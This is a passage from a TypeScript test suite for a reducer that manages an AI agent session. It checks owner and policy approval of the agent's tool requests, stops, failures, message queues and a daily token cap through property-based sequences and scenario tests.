    decided: new Set(),
    ruled: new Set(),
    capped: new Set(),
    held: new Set(),
    retracted: new Set(),
    afterWithdrawal: 0,
    ended: new Set(),
    inputs: 0,
  };
  for (let seed = 1; seed <= SEQUENCES; seed += 1) {
    const world = worldOf(seed);
    const { play, roll } = world;
    const fail = (property: Property, problem: string): void => {
      if (failures.has(property)) return;
      const trail = play.steps
        .slice(-8)
        .map((step) => `${step.input?.type} in ${step.before.stage}`)
        .join(', ');
      failures.set(property, `seed ${seed}, input ${play.steps.length}: ${problem} (after: ${trail})`);
    };
    play.report = fail;
    const apply = (input: SessionInput): void => {
      const judgedFrom = play.judged.length;
      try {
        play.send(input);
      } catch (error) {
        fail('total', `reduce threw: ${error instanceof Error ? error.message : String(error)}`);
        return;
      }
      const step = play.steps.at(-1);
      if (step === undefined) return;
      audit(world, step, play.judged.slice(judgedFrom), fail);
      witnessed(seen, world, step);
      seen.inputs += 1;
      seen.stages.add(play.stage);
      for (const effect of step.effects) {
        seen.effects.add(effect.type);
        if (effect.type === 'say') seen.sayings.add(effect.what.kind);
        if (effect.type === 'say' && effect.what.kind === 'daily_cap') {
          const asked = effect.durable ? 'unasked' : 'asked';
          seen.capped.add(`${asked}, ${effect.what.kept > 0 ? 'some' : 'none'} kept`);
        }
        if (effect.type === 'put_approval') seen.decided.add(effect.record.state);
        if (effect.type === 'put_approval' && effect.record.rule !== undefined)
          seen.ruled.add(effect.record.state);
        if (effect.type === 'activity_done')
          seen.ended.add(effect.ended ?? `finished ${effect.finished?.outcome}`);
      }
    };
    for (let count = 0; count < INPUTS_PER_SEQUENCE; count += 1) {
      if (roll.chance(0.3))
        play.pass(roll.pick([1, 500, 20 * SECOND, 3 * MINUTE, 45 * MINUTE, 3 * 60 * MINUTE]));
      // The cap of the day is used up now and then, and not for long: a session that cannot start shows little.
      if (roll.chance(0.03)) play.tokensToday = roll.pick([LIMITS.dailyTokenCap, 2 * LIMITS.dailyTokenCap]);
      else if (roll.chance(0.2)) play.tokensToday = roll.pick([0, 10, LIMITS.dailyTokenCap - 1]);
      if (roll.chance(0.1)) flip(world);
      apply(roll.chance(0.8) ? likelyInput(world) : anyInput(world));
    }
    // The agent ends in the end, as the guarantee about permission requests supposes.
    if (play.state.agent === 'opening') apply(opened);
    if (play.state.agent !== 'none') apply(ended);
    if (
      play.state.approvals.length > 0 ||
      [...world.asked.keys()].some((callId) => world.answered.get(callId) !== 1)
    ) {
      fail('answered', 'a call is not answered exactly once at the end of the sequence');
    }
    const missing = lost(world);
    if (missing !== undefined) fail('messages', missing);
  }
  return { failures, seen };
}

describe('any sequence of inputs, in any order', { timeout: 120_000 }, () => {
  let run: ReturnType<typeof playSequences> | undefined;
  /** The sequences are played once, by whichever test asks first. */
  const failure = (property: Property): string | undefined => {
    run ??= playSequences();
    return run.failures.get(property);
  };

  it('never makes reduce throw, change the state it was given or log an error', () => {
    assert.equal(failure('total'), undefined);
  });

  it('keeps the table of stages', () => {
    assert.equal(failure('stages'), undefined);
  });

  it('keeps every other field of the state where the header says it belongs', () => {
    assert.equal(failure('fields'), undefined);
  });

  it('answers every permission request with exactly one permit, at the latest when the agent has ended', () => {
    assert.equal(failure('answered'), undefined);
  });

  it('allows only what the policy allows, or what the owner approved and the policy did not refuse', () => {
    assert.equal(failure('allows'), undefined);
  });

  it('never asks the policy under auto on a machine without automatic mode', () => {
    assert.equal(failure('judge'), undefined);
  });

  it('stores a decision before the agent hears of it', () => {
    assert.equal(failure('stored first'), undefined);
  });

  it('never quotes text that came in inside a log line', () => {
    assert.equal(failure('logs'), undefined);
  });

  it('never sets a timer to a negative or non-finite time, and never leaves a stage that waits for a timer without it', () => {
    assert.equal(failure('timers'), undefined);
  });

  it('tells an open agent the mode its requests are judged under, at the latest when it has opened', () => {
    assert.equal(failure('mode'), undefined);
  });

  it('loses no message on any day: each is handed to an agent once, answers a request, is taken back by the owner or with its thread, or still waits', () => {
    assert.equal(failure('messages'), undefined);
  });

  it('says the cap of the day only where a turn would have started, with the number of messages that wait, the one that asked for a turn among them, and calls the owner only where nobody asked', () => {
    assert.equal(failure('cap'), undefined);
  });

  it('takes the start of a task back with its first message: nothing that waited with it reaches an agent, and the mode is ask; any other message is taken back alone', () => {
    assert.equal(failure('withdrawn'), undefined);
  });

  it('names the rule of the policy in the record of every decision the policy made, and in no other', () => {
    assert.equal(failure('rules'), undefined);
  });

  it('answers every stop of the owner, unless a shutdown or a lost thread speaks for it', () => {
    assert.equal(failure('stops'), undefined);
  });

  it('has effects that fit the state: the activity message, and no call on an agent the session does not have', () => {
    assert.equal(failure('effects'), undefined);
  });

  it('reaches every stage, every effect, every saying and every way an approval and an activity message end', () => {
    run ??= playSequences();
    const { seen } = run;
    assert.equal(seen.inputs >= SEQUENCES * INPUTS_PER_SEQUENCE, true);
    assert.deepEqual([...seen.stages].sort(), [...STAGES].sort());
    const effects: Record<SessionEffect['type'], true> = {
      say: true,
      redraw_control: true,
      approval_outcome: true,
      activity: true,
      activity_done: true,
      slot_request: true,
      slot_release: true,
      agent_open: true,
      agent_send: true,
      agent_set_mode: true,
      agent_stop: true,
      agent_close: true,
      permit: true,
      put_approval: true,
      timer: true,
      usage: true,
      log: true,
    };
    assert.deepEqual([...seen.effects].sort(), Object.keys(effects).sort());
    assert.deepEqual([...seen.sayings].sort(), Object.keys(SAYINGS).sort());
    assert.deepEqual([...seen.decided].sort(), [
      'allowed',
      'approved',
      'cancelled',
      'denied',
      'expired',
      'pending',
      'superseded',
    ]);
    // Both decisions the policy makes for an open approval, and the cap of the day said both to
    // an owner who asked and to one who did not.
    assert.deepEqual([...seen.ruled].sort(), ['allowed', 'denied']);
    assert.deepEqual([...seen.capped].sort(), ['asked, none kept', 'asked, some kept', 'unasked, some kept']);
    for (const end of [
      'cancelled',
      'interrupted',
      'failed',
      'finished completed',
      'finished interrupted',
      'finished limit',
      'finished failed',
    ]) {
      assert.equal(seen.ended.has(end), true, `an activity message ended as ${end}`);
    }
  });

  it('meets the cap of the day wherever it keeps a message, and the owner taking back a first message wherever one waits', () => {
    run ??= playSequences();
    const { seen } = run;
    for (const where of ['begin in dormant', 'message in dormant', 'message in idle', 'message in closing']) {
      assert.equal(seen.held.has(where), true, `the cap of the day kept a message: ${where}`);
    }
    for (const stage of ['dormant', 'queued', 'opening', 'closing']) {
      for (const how of ['alone', 'with others']) {
        const taken = `the first message ${how}, in ${stage}`;
        assert.equal(seen.retracted.has(taken), true, `the owner took back ${taken}`);
      }
    }
    assert.equal(seen.retracted.has('the first message of a task in automatic mode'), true);
    assert.equal(seen.retracted.has('another message'), true);
    // The sessions went on afterwards: that nothing of a withdrawn start reached an agent means
    // little unless other messages did.
    assert.equal(seen.afterWithdrawal >= 1000, true, `${seen.afterWithdrawal} messages reached an agent`);
  });
});

// ----------------------------------------------------------------------------- scenarios

/** The messages that were handed to the agent, in order. */
function sent(effects: readonly SessionEffect[]): string[] {
  return of(effects, 'agent_send').map((effect) => effect.message.id);
}

function waitingIds(play: Play): string[] {
  return play.state.record.waiting.map((waits) => waits.id);
}

/** What `effects` say, in order. */
function said(effects: readonly SessionEffect[]): Saying[] {
  return of(effects, 'say').map((effect) => effect.what);
}

describe('scenarios the design review found', () => {
  it('a second message right after the first, before the agent has reported anything', () => {
    // While the session waits for its slot and its agent, the message waits with the first one.
    const play = queued();
    assert.equal(words(play.send(reply('m-2'))), '-');
    play.send(granted);
    assert.equal(words(play.send(reply('m-3'))), '-');
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2', 'm-3']);
    const handed = play.send(opened);
    assert.equal(
      words(handed),
      'agent_set_mode agent_send agent_send agent_send activity start:turn start:tick',
    );
    assert.deepEqual(sent(handed), ['m-1', 'm-2', 'm-3']);
    assert.deepEqual(waitingIds(play), []);

    // The turn began with the hand-over: the next message finds it, and joins it.
    assert.equal(play.stage, 'running');
    assert.deepEqual(play.state.turn, startTurn(play.now));
    const joined = play.send(reply('m-4'));
    assert.equal(words(joined), 'agent_send');
    assert.deepEqual(sent(joined), ['m-4']);
    assert.deepEqual(waitingIds(play), []);
    assert.equal(play.stage, 'running');
  });

  it('a message, a stop and an eviction right after a hand-over in idle', () => {
    const handOver = (): Play => {
      const play = idle();
      play.pass(MINUTE);
      const effects = play.send(reply('m-2'));
      assert.equal(words(effects), 'agent_send activity start:turn start:tick stop:idle');
      assert.equal(play.stage, 'running');
      assert.deepEqual(play.state.turn, startTurn(play.now));
      return play;
    };

    const joined = handOver();
    assert.equal(words(joined.send(reply('m-3'))), 'agent_send');
    assert.equal(joined.stage, 'running');

    const stopped = handOver();
    assert.equal(words(stopped.send(stop('owner'))), 'agent_stop stop:turn activity');
    assert.equal(stopped.stage, 'closing');
    assert.deepEqual(stopped.state.stopping, { reason: 'owner', cutTurn: true });

    // An eviction is for an agent that is idle. This one has a turn: it stays.
    const evicted = handOver();
    assert.deepEqual(evicted.send(evict), []);
    assert.equal(evicted.stage, 'running');

    // Neither does the idle timer of the turn before close it.
    const timed = handOver();
    assert.deepEqual(timed.send(fire('idle')), []);
    assert.equal(timed.stage, 'running');
  });

  it('stop pressed twice', () => {
    const play = running();
    assert.equal(words(play.send(stop('owner'))), 'agent_stop stop:turn activity');
    const once = play.state;
    // The second press finds a stop under way: nothing is done to the agent, and nothing changes but the time.
    assert.deepEqual(play.send(stop('owner')), []);
    assert.deepEqual(play.state, once);
    assert.deepEqual(play.send(stop('timeout')), []);
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: true });
    const end = play.play(turnEnd('interrupted'), ended);
    assert.equal(
      words(end),
      'done:interrupted stop:tick stop:turn stop:idle stop:turn stop:tick say:stopped slot_release',
    );
    assert.deepEqual(
      of(play.effects, 'say').filter((effect) => effect.what.kind === 'stopped'),
      [
        {
          type: 'say',
          what: { kind: 'stopped', reason: 'owner', undelivered: 0 },
          durable: true,
          mention: false,
        },
      ],
    );
    assert.equal(of(play.effects, 'agent_stop').length, 1);
    assert.equal(play.stage, 'dormant');
    // A third press, when it is all over, is answered like any stop of nothing.
    assert.equal(words(play.send(stop('owner'))), 'say:nothing_running');
  });

  it('stop while opening, and then the agent opens', () => {
    const play = opening();
    play.send(reply('m-2'));
    assert.deepEqual(play.send(stop('owner')), []);
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: false });
    // The owner took the task back, and with it what was waiting.
    assert.deepEqual(waitingIds(play), []);
    assert.equal(play.stage, 'opening');

    assert.equal(words(play.send(opened)), 'agent_close done:cancelled stop:tick');
    assert.equal(play.stage, 'closing');
    assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick say:stopped slot_release');
    assert.deepEqual(sayOf(play.effects, 'stopped').what, {
      kind: 'stopped',
      reason: 'owner',
      undelivered: 0,
    });
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.stopping, undefined);
    // Nothing was ever handed to the agent, and its mode was never set.
    assert.deepEqual(of(play.effects, 'agent_send'), []);
    assert.deepEqual(of(play.effects, 'agent_set_mode'), []);
  });

  it('stop while opening, and then the agent cannot be opened instead', () => {
    const play = opening();
    play.send(stop('owner'));
    const effects = play.send({ type: 'open_failed', message: 'no such binary' });
    // The owner is told what was asked for, a stop, and not that something failed.
    assert.equal(words(effects), 'done:cancelled stop:tick slot_release say:stopped');
    assert.deepEqual(sayOf(effects, 'stopped').what, { kind: 'stopped', reason: 'owner', undelivered: 0 });
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.stopping, undefined);
    assert.equal(play.state.since, undefined);

    // A shutdown keeps the message, and says that it is still there.
    const shutdown = opening();
    shutdown.send(stop('shutdown'));
    assert.deepEqual(waitingIds(shutdown), ['m-1']);
    const down = shutdown.send({ type: 'open_failed', message: 'no such binary' });
    assert.equal(words(down), 'done:interrupted stop:tick slot_release say:stopped');
    assert.deepEqual(sayOf(down, 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'shutdown', undelivered: 1 },
      durable: true,
      mention: true,
    });
    assert.deepEqual(waitingIds(shutdown), ['m-1']);

    // Without a stop the failure itself is told, with the messages that stay behind.
    const plain = opening();
    plain.send(reply('m-2'));
    const failure = plain.send({ type: 'open_failed', message: 'no such binary' });
    assert.equal(words(failure), 'done:failed stop:tick slot_release say:open_failed');
    assert.deepEqual(sayOf(failure, 'open_failed').what, {
      kind: 'open_failed',
      message: 'no such binary',
      undelivered: 2,
    });
    assert.deepEqual(waitingIds(plain), ['m-1', 'm-2']);
    assert.equal(plain.stage, 'dormant');
    // Nothing starts by itself afterwards: the owner continues.
    assert.equal(words(plain.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(plain), ['m-1', 'm-2']);
  });

  it('a reply while a stop is under way', () => {
    const play = stopping();
    // The agent is not sent anything while it is being stopped: the reply waits.
    assert.deepEqual(play.send(reply('m-2')), []);
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.equal(words(play.send(turnEnd('interrupted'))), 'done:interrupted stop:tick stop:turn');
    const effects = play.send(ended);
    // The session goes on with the reply by itself, so the stop names no message left behind.
    assert.equal(
      words(effects),
      'stop:idle stop:turn stop:tick say:stopped slot_release slot_request activity',
    );
    assert.deepEqual(sayOf(effects, 'stopped').what, { kind: 'stopped', reason: 'owner', undelivered: 0 });
    assert.equal(play.stage, 'queued');
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.equal(play.state.stopping, undefined);

    // It continues the conversation the agent announced.
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);
    assert.equal(play.stage, 'running');
  });

  it('a reply while a shutdown is under way stays behind, and the owner is told how many', () => {
    const play = running();
    play.send(stop('shutdown'));
    play.send(reply('m-2'));
    const effects = play.send(ended);
    assert.equal(words(effects), 'done:interrupted stop:tick stop:idle stop:turn say:stopped slot_release');
    assert.deepEqual(sayOf(effects, 'stopped').what, { kind: 'stopped', reason: 'shutdown', undelivered: 1 });
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), ['m-2']);
  });

  it('a turn that completes while it is being stopped still says its answer, and nothing else', () => {
    const play = stopping();
    play.send(text('It was done before the stop arrived.'));
    const effects = play.send(completed);
    assert.equal(words(effects), 'done:completed stop:tick stop:turn say:answer');
    assert.deepEqual(sayOf(effects, 'answer'), {
      type: 'say',
      what: { kind: 'answer', text: 'It was done before the stop arrived.', dropped: 0 },
      durable: true,
      mention: false,
    });
    assert.equal(play.stage, 'closing');
    // The stop is still told when the agent has ended.
    assert.deepEqual(said(play.send(ended)), [{ kind: 'stopped', reason: 'owner', undelivered: 0 }]);

    // A turn that did not complete says nothing here: the stop says it all.
    for (const end of [
      turnEnd('interrupted'),
      turnEnd('failed', { error: { class: 'server', message: 'no' } }),
    ]) {
      const cut = stopping();
      cut.send(text('Half an answer.'));
      assert.deepEqual(said(cut.send(end)), []);
    }
  });

  it('a fatal event while a stop is under way is part of the stop, and the owner is told that it stopped', () => {
    // A driver kills an agent that does not end its turn in time, and reports that as a fatal event.
    for (const resumable of [true, false]) {
      const play = stopping();
      const died = play.send(fatal(resumable, 'killed after the interrupt'));
      assert.equal(words(died), 'done:failed stop:tick');
      assert.equal(play.state.died, undefined);
      const effects = play.send(ended);
      assert.deepEqual(said(effects), [{ kind: 'stopped', reason: 'owner', undelivered: 0 }]);
      assert.equal(play.stage, 'dormant');
    }
  });

  it('a second fatal event does not replace what the first one said', () => {
    const play = running();
    play.play(fatal(true, 'the first word'), fatal(false, 'the second word'), ended);
    assert.deepEqual(sayOf(play.effects, 'agent_died').what, {
      kind: 'agent_died',
      message: 'the first word',
      lost: false,
      undelivered: 0,
    });
  });

  it('fatal, then a reply, then agent_ended', () => {
    const play = running();
    play.send(text('half an answer'));
    const died = play.send(fatal(true, 'the process exited with code 1'));
    // Nothing is said yet: the buttons would not work before the agent has ended.
    assert.equal(words(died), 'done:failed stop:tick');
    assert.equal(play.stage, 'closing');
    assert.deepEqual(play.state.died, { message: 'the process exited with code 1', lost: false });
    assert.equal(play.state.turn, undefined);

    assert.deepEqual(play.send(reply('m-2')), []);
    assert.deepEqual(waitingIds(play), ['m-2']);

    const effects = play.send(ended);
    assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:agent_died slot_release');
    assert.deepEqual(sayOf(effects, 'agent_died'), {
      type: 'say',
      what: { kind: 'agent_died', message: 'the process exited with code 1', lost: false, undelivered: 1 },
      durable: true,
      mention: true,
    });
    // Nothing is opened again without the owner: the reply stays behind.
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.equal(play.state.died, undefined);

    // The owner continues, and what waited is what continues.
    assert.equal(words(play.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
  });

  it('a fatal event that cannot be resumed loses the conversation, and only starting afresh goes on', () => {
    const play = running();
    play.send(fatal(false, 'the transcript is gone'));
    assert.deepEqual(play.state.died, { message: 'the transcript is gone', lost: true });
    play.send(reply('m-2'));
    const effects = play.send(ended);
    assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:agent_died slot_release');
    assert.deepEqual(sayOf(effects, 'agent_died').what, {
      kind: 'agent_died',
      message: 'the transcript is gone',
      lost: true,
      undelivered: 1,
    });
    assert.equal(play.stage, 'failed');
    assert.equal(play.state.record.phase, 'failed');

    const more = play.send(reply('m-3'));
    assert.deepEqual(said(more), [{ kind: 'cannot_continue', undelivered: 2 }]);
    assert.deepEqual(said(play.send(resume)), [{ kind: 'cannot_continue', undelivered: 2 }]);
    assert.equal(play.stage, 'failed');

    // Starting afresh forgets the conversation and begins a new one with what waited.
    assert.equal(words(play.send(fresh)), 'slot_request activity');
    assert.equal(play.stage, 'queued');
    assert.equal(play.state.record.agentSessionId, undefined);
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
    assert.deepEqual(sent(play.send(opened)), ['m-2', 'm-3']);
  });

  it('a fatal event without a known conversation loses nothing', () => {
    const play = opening();
    play.send(opened);
    // The agent died before it announced a session: there is no conversation to lose.
    play.play(fatal(false), ended);
    assert.equal(play.stage, 'dormant');
    assert.equal(sayOf(play.effects, 'agent_died').what.lost, false);
  });

  it('a click racing a reply and an expiry for the same approval', () => {
    const answers = (play: Play): [boolean, string][] =>
      of(play.effects, 'permit').map((permit) => [
        permit.decision.allow,
        permit.decision.allow ? '' : permit.decision.message,
      ]);
    const decisions = (play: Play): string[] =>
      of(play.effects, 'put_approval')
        .map((effect) => effect.record.state)
        .filter((state) => state !== 'pending');

    // The click comes first: the reply is then a message for the agent, and the expiry finds nothing.
    const clicked = waiting();
    const id = approvalId(clicked);
    clicked.send(click(id, 'approve'));
    assert.equal(words(clicked.send(reply('m-2', 'go on'))), 'agent_send');
    clicked.pass(LIMITS.approvalTtlMs);
    assert.deepEqual(clicked.send(fire(`expire:${id}`)), []);
    assert.deepEqual(clicked.send(fire(`remind:${id}`)), []);
    assert.deepEqual(decisions(clicked), ['approved']);
    assert.deepEqual(answers(clicked), [[true, '']]);
    assert.equal(clicked.stage, 'running');

    // The reply comes first: the click on the card, which is still there, counts for nothing.
    const replied = waiting();
    const second = approvalId(replied);
    replied.send(reply('m-2', 'do it differently'));
    assert.deepEqual(replied.send(click(second, 'approve')), []);
    replied.pass(LIMITS.approvalTtlMs);
    assert.deepEqual(replied.send(fire(`expire:${second}`)), []);
    assert.deepEqual(decisions(replied), ['superseded']);
    assert.deepEqual(answers(replied), [
      [false, denyMessage({ why: 'answered', text: 'do it differently' })],
    ]);
    assert.equal(replied.stage, 'running');

    // The expiry comes first: the turn is stopped, the click counts for nothing and the reply waits.
    const expired = waiting();
    const third = approvalId(expired);
    expired.pass(LIMITS.approvalTtlMs);
    assert.equal(
      words(expired.send(fire(`expire:${third}`))),
      'decide:expired agent_stop stop:turn activity',
    );
    assert.deepEqual(expired.send(click(third, 'approve')), []);
    assert.deepEqual(expired.send(reply('m-2', 'too late')), []);
    assert.deepEqual(decisions(expired), ['expired']);
    assert.deepEqual(answers(expired), [[false, denyMessage({ why: 'expired' })]]);
    assert.equal(expired.stage, 'closing');
    assert.deepEqual(expired.state.stopping, { reason: 'approval_expired', cutTurn: true });
    assert.deepEqual(waitingIds(expired), ['m-2']);
  });

  it('approve when the policy now denies', () => {
    const play = waiting();
    const open = openApproval(play);
    // The request was asked about when it came. Since then the path it names has become protected.
    play.policy = () => ({ verdict: 'deny', rule: 'protected-path' });
    const effects = play.send(click(open.record.id, 'approve'));
    assert.equal(words(effects), 'decide:denied say:policy_denied start:turn activity start:tick');
    // The record says who refused: a click on the decided card is answered from it.
    assert.deepEqual(only(of(effects, 'put_approval'), 'record stored').record, {
      ...open.record,
      state: 'denied',
      resolvedAt: play.now,
      rule: 'protected-path',
    });
    assert.deepEqual(permitOf(effects), {
      type: 'permit',
      callId: open.callId,
      decision: { allow: false, message: denyMessage({ why: 'policy', rule: 'protected-path' }) },
    });
    assert.deepEqual(only(of(effects, 'approval_outcome'), 'outcome'), {
      type: 'approval_outcome',
      refs: [ref(CARD_TS)],
      state: 'denied',
      summary: 'Bash summary',
      rule: 'protected-path',
    });
    assert.deepEqual(said(effects), [{ kind: 'policy_denied', rule: 'protected-path', tool: 'Bash' }]);
    assert.equal(permitLog(effects).fields?.rule, 'protected-path');
    assert.equal(play.stage, 'running');
  });

  it('a switch to automatic with one request the policy allows, one it still asks about and one it denies', () => {
    const play = running();
    play.play(ask(requestOf('Bash')), ask(requestOf('WebFetch')), ask(requestOf('Fickle')));
    const [allowed, asked, denied] = play.state.approvals;
    assert.ok(allowed && asked && denied);
    for (const open of [allowed, asked, denied])
      play.send(posted(open.record.id, `1700000000.00${open.record.id.slice(-1)}`));

    const effects = play.send(setMode('auto'));
    assert.equal(words(effects), 'agent_set_mode redraw_control activity decide:allowed decide:denied');
    assert.deepEqual(
      of(effects, 'permit').map((permit) => [permit.callId, permit.decision.allow]),
      [
        [allowed.callId, true],
        [denied.callId, false],
      ],
    );
    assert.deepEqual(
      of(effects, 'approval_outcome').map((outcome) => [outcome.state, outcome.rule]),
      [
        ['allowed', 'command-auto'],
        ['denied', 'edit-outside'],
      ],
    );
    assert.deepEqual(
      of(effects, 'put_approval').map((stored) => [stored.record.state, stored.record.rule]),
      [
        ['allowed', 'command-auto'],
        ['denied', 'edit-outside'],
      ],
    );
    // The one the policy still asks about keeps its card, its timers and the wait.
    assert.deepEqual(
      play.state.approvals.map((open) => open.callId),
      [asked.callId],
    );
    assert.equal(play.stage, 'waiting_approval');
    assert.equal(play.timers.has(`expire:${asked.record.id}`), true);
    assert.equal(play.timers.has(`expire:${allowed.record.id}`), false);
    assert.equal(play.timers.has('turn'), false);
    assert.notEqual(play.state.turn?.waitingSince, undefined);

    // The owner decides it, and the turn goes on.
    assert.equal(
      words(play.send(click(asked.record.id, 'approve'))),
      'decide:approved start:turn activity start:tick',
    );
    assert.equal(play.stage, 'running');
  });

  it('the button that approves and switches to automatic decides the others as the switch does', () => {
    const play = running();
    play.play(ask(requestOf('WebFetch')), ask(requestOf('Bash')), ask(requestOf('Fickle')));
    const [clicked, allowed, denied] = play.state.approvals;
    assert.ok(clicked && allowed && denied);
    const effects = play.send(click(clicked.record.id, 'approve_auto'));
    assert.equal(
      words(effects),
      'decide:approved agent_set_mode redraw_control activity decide:allowed:unposted decide:denied:unposted start:turn activity start:tick',
    );
    assert.deepEqual(
      of(effects, 'permit').map((permit) => [permit.callId, permit.decision.allow]),
      [
        [clicked.callId, true],
        [allowed.callId, true],
        [denied.callId, false],
      ],
    );
    // The owner decided the one that was clicked, the policy the two others.
    assert.deepEqual(
      of(effects, 'put_approval').map((stored) => [stored.record.state, stored.record.rule]),
      [
        ['approved', undefined],
        ['allowed', 'command-auto'],
        ['denied', 'edit-outside'],
      ],
    );
    assert.equal(play.state.record.mode, 'auto');
    assert.equal(play.stage, 'running');
  });

  it('a request with the id of an open one', () => {
    const play = running();
    const first = requestOf('Bash', { id: 'toolu-1' });
    play.send(ask(first));
    const twin = ask(requestOf('Edit', { id: 'toolu-1' }));
    const effects = play.send(twin);
    // Nobody is asked twice about one id: the second is refused and the first stays open.
    assert.equal(words(effects), 'permit:deny log:info');
    assert.deepEqual(permitOf(effects), {
      type: 'permit',
      callId: twin.callId,
      decision: { allow: false, message: denyMessage({ why: 'duplicate' }) },
    });
    assert.deepEqual(permitLog(effects).fields, {
      callId: twin.callId,
      tool: 'Edit',
      kind: 'edit',
      answer: 'deny',
      reason: 'duplicate',
      approvalId: approvalId(play),
    });
    assert.deepEqual(
      play.state.approvals.map((open) => open.request),
      [first],
    );

    // The id is free again once its request is decided. A driver uses the same id in every turn.
    play.send(click(approvalId(play), 'deny'));
    const again = play.send(ask(requestOf('Bash', { id: 'toolu-1' })));
    assert.equal(words(again), 'put:pending say:approval stop:turn activity');
    assert.equal(play.state.approvals.length, 1);
  });

  it('two requests open and one voided', () => {
    const play = running();
    play.pass(MINUTE);
    play.play(ask(requestOf('Bash')), ask(requestOf('Edit')));
    const [first, second] = play.state.approvals;
    assert.ok(first && second);
    play.send(posted(first.record.id));
    const since = play.now;
    play.pass(5 * MINUTE);

    const effects = play.send({ type: 'permission_void', callId: first.callId });
    assert.equal(words(effects), 'decide:cancelled');
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'cancelled' }));
    // The other request is still open: the turn keeps waiting, and the wait keeps its beginning.
    assert.equal(play.stage, 'waiting_approval');
    assert.deepEqual(
      play.state.approvals.map((open) => open.callId),
      [second.callId],
    );
    assert.equal(play.state.turn?.waitingSince, since);
    assert.equal(play.timers.has('turn'), false);

    // A call that is not open, or was voided before, changes nothing.
    assert.deepEqual(play.send({ type: 'permission_void', callId: first.callId }), []);
    assert.deepEqual(play.send({ type: 'permission_void', callId: 'call-unknown' }), []);

    play.pass(MINUTE);
    const last = play.send({ type: 'permission_void', callId: second.callId });
    assert.equal(words(last), 'decide:cancelled:unposted start:turn activity start:tick');
    assert.equal(play.stage, 'running');
    assert.equal(play.state.turn?.uncountedMs, 6 * MINUTE);
  });

  it('turn_end with a request open', () => {
    const play = waiting();
    play.send(text('I asked and then gave up.'));
    const open = openApproval(play);
    const effects = play.send(completed);
    // The request is decided first, so that its call is answered before the turn is reported over.
    assert.equal(words(effects), 'decide:cancelled done:completed stop:tick stop:turn say:answer start:idle');
    assert.equal(permitOf(effects).callId, open.callId);
    assert.equal(denial(permitOf(effects)), denyMessage({ why: 'cancelled' }));
    assert.equal(sayOf(effects, 'answer').what.text, 'I asked and then gave up.');
    assert.equal(play.stage, 'idle');
    assert.deepEqual(play.state.approvals, []);
    assert.equal(play.state.turn, undefined);
  });

  it('turn_end with more', () => {
    const play = running();
    play.play(text('The first answer.'), agent({ type: 'usage', inputTokens: 10, outputTokens: 5 }));
    play.pass(MINUTE);
    const effects = play.send(turnEnd('completed', { more: true }));
    // The agent holds input no turn has taken up: its turn begins at once, and the session is not idle in between.
    assert.equal(
      words(effects),
      'done:completed stop:tick stop:turn say:answer start:turn start:tick activity',
    );
    assert.equal(play.stage, 'running');
    assert.deepEqual(play.state.turn, startTurn(play.now));
    assert.equal(play.timers.has('idle'), false);
    assert.deepEqual(of(effects, 'timer').slice(-2), [
      { type: 'timer', name: 'turn', ms: LIMITS.turnTimeoutMs },
      { type: 'timer', name: 'tick', ms: TICK_MS },
    ]);

    // The second turn is one of its own: its answer and its numbers are its own.
    play.send(text('The second answer.'));
    const second = play.send(completed);
    assert.equal(words(second), 'done:completed stop:tick stop:turn say:answer start:idle');
    assert.equal(sayOf(second, 'answer').what.text, 'The second answer.');
    assert.equal(only(of(second, 'activity_done'), 'end').finished?.inputTokens, 0);
    assert.equal(play.stage, 'idle');

    // A turn that fails and is followed by another is reported and followed all the same.
    const failing = running();
    const failedThenMore = failing.send(turnEnd('failed', { more: true }));
    assert.equal(
      words(failedThenMore),
      'done:failed stop:tick stop:turn say:turn_failed start:turn start:tick activity',
    );
    assert.equal(failing.stage, 'running');

    // While the agent is being closed, no turn follows.
    const closingNow = stopping();
    assert.equal(
      words(closingNow.send(turnEnd('interrupted', { more: true }))),
      'done:interrupted stop:tick stop:turn',
    );
    assert.equal(closingNow.stage, 'closing');
    assert.equal(closingNow.state.turn, undefined);
  });

  it('a turn the agent starts by itself in idle', () => {
    for (const first of [
      agent({ type: 'turn_start' }),
      text('A command I left running has ended.'),
      agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read log.txt' }),
      turnEnd('completed', { more: true }),
    ]) {
      const play = idle();
      play.pass(MINUTE);
      const effects = play.send(first);
      assert.equal(words(effects), 'stop:idle start:turn start:tick activity', first.type);
      assert.equal(play.stage, 'running');
      assert.equal(play.state.turn?.startedAt, play.now);
      assert.equal(play.timers.has('idle'), false);
    }

    const play = idle();
    play.send(agent({ type: 'turn_start' }));
    assert.deepEqual(play.state.turn, startTurn(play.now));
    // What the event carried belongs to the turn it began.
    const written = idle();
    written.send(text('A command I left running has ended.'));
    assert.deepEqual(written.state.turn?.answer, ['A command I left running has ended.']);
    const stepped = idle();
    stepped.send(agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read log.txt' }));
    assert.deepEqual(stepped.state.turn?.steps, [{ label: 'Read log.txt', status: 'running' }]);

    // The turn ends like any other.
    const end = written.send(completed);
    assert.equal(words(end), 'done:completed stop:tick stop:turn say:answer start:idle');
    assert.equal(written.stage, 'idle');

    // Without a turn, an end that announces nothing begins nothing; neither does what the agent used.
    const quiet = idle();
    assert.deepEqual(quiet.send(completed), []);
